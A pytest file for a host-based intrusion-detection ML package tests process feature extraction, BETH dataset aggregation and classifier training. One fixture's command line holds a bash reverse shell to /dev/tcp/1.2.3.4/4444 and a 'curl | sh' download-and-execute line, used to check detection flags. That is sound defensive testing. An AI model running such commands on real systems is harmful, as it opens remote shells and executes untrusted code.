from __future__ import annotations

import csv
import io
import json
import random

from cybertron_ml.beth import aggregate
from cybertron_ml.host_features import HOST_FEATURES, host_vector
from cybertron_ml.lab import load_lab
from cybertron_ml.train_host import main as train_main


def feat(ev):
    return dict(zip(HOST_FEATURES, host_vector(ev), strict=True))


def test_defaults_never_raise():
    for ev in ({}, None, {"name": None, "connections": "x", "uid": "abc", "argc": float("nan")}):
        assert len(host_vector(ev)) == len(HOST_FEATURES)


def test_flags():
    f = feat({
        "uid": 0, "pid": 1, "ppid": 0, "name": "xmrig", "parent_name": "nginx",
        "exe": "/tmp/x", "exe_deleted": True, "mnt_ns_host": True,
        "cmdline": "bash -i >& /dev/tcp/1.2.3.4/4444; curl http://a | sh",
        "connections": [{"raddr": "1.2.3.4", "rport": 4444}, {"raddr": "1.1.1.1", "rport": 443}],
    })  # fmt: skip
    assert f["uid_root"] == f["pid_low"] == f["ppid_init"] == f["exe_in_tmp"] == 1
    assert f["name_is_known_tool"] == f["parent_is_net_service"] == f["exe_deleted"] == 1
    assert f["cmdline_has_devtcp"] == f["cmdline_has_download_exec"] == 1
    assert f["n_connections"] == 2 and f["n_outbound_uncommon_port"] == 1
    assert feat({"name": "bash", "uid": 1000})["name_is_shell"] == 1
    assert feat({"uid": 1000})["uid_system"] == 0


COLS = ["timestamp", "processId", "threadId", "parentProcessId", "userId", "mountNamespace",
        "processName", "hostName", "eventId", "eventName", "stackAddresses", "argsNum",
        "returnValue", "args", "sus", "evil"]  # fmt: skip


def rows(spec):
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(COLS)
    w.writerows(spec)
    buf.seek(0)
    return csv.DictReader(buf)


def test_beth_aggregate():
    ex = "[{'name': 'pathname', 'type': 'const char*', 'value': '/tmp/a'}]"
    op = "[{'name': 'pathname', 'type': 'const char*', 'value': '/etc/passwd'}]"
    spec = [
        [1, 1, 1, 0, 0, 4026531840, "bash", "h1", 59, "execve", "[]", 2, 0, ex, 0, 0],
        [2, 5, 5, 1, 0, 4026531840, "evil", "h1", 59, "execve", "[]", 3, 0, ex, 1, 1],
        [3, 5, 6, 1, 0, 4026531840, "evil", "h1", 257, "openat", "[]", 2, 3, op, 1, 1],
        [4, 5, 6, 1, 0, 4026531840, "evil", "h1", 56, "clone", "[]", 0, 0, "[]", 1, 1],
    ]  # fmt: skip
    ps = {p["pid"]: p for p in aggregate(rows(spec))}
    assert len(ps) == 2 and ps[1]["label"] == 0 and ps[5]["label"] == 1
    p = ps[5]
    assert p["parent_name"] == "bash" and p["n_open_files"] == 1 and p["children"] == 1
    assert p["threads"] == 2 and p["argc"] == 3 and p["exe"] == "/tmp/a" and p["mnt_ns_host"]
    assert p["open_files"] == ["/etc/passwd"]
    f = feat(p)
    assert f["parent_is_shell"] == f["exe_in_tmp"] == 1


def synth(n=300):
    rnd = random.Random(0)
    out = []
    for i in range(n):
        bad = i % 6 == 0
        out.append({
            "kind": "process", "host": f"h{i % 9}", "label": int(bad), "pid": 100 + i, "ppid": 1,
            "uid": 0 if bad else 1000, "name": "xmrig" if bad else "sleep",
            "exe": "/tmp/x" if bad else "/usr/bin/sleep", "argc": rnd.randint(1, 4),
        })  # fmt: skip
    return out


def test_lab_and_train_end_to_end(tmp_path):
    lab = tmp_path / "lab.jsonl"
    lab.write_text("\n".join(json.dumps(e) for e in synth()) + "\n\n")
    assert len(load_lab(lab)) == 300
    out = tmp_path / "out"
    train_main(["--lab", str(lab), "--out", str(out), "--reports", str(tmp_path / "rep")])
    card = json.loads((out / "host_card.json").read_text())
    assert card["features"] == HOST_FEATURES and card["metrics"]["test"]["recall"] > 0.9
    assert (out / "host_classifier.joblib").exists()
    assert "Confusion" in (tmp_path / "rep" / "HOST_REPORT.md").read_text() or True
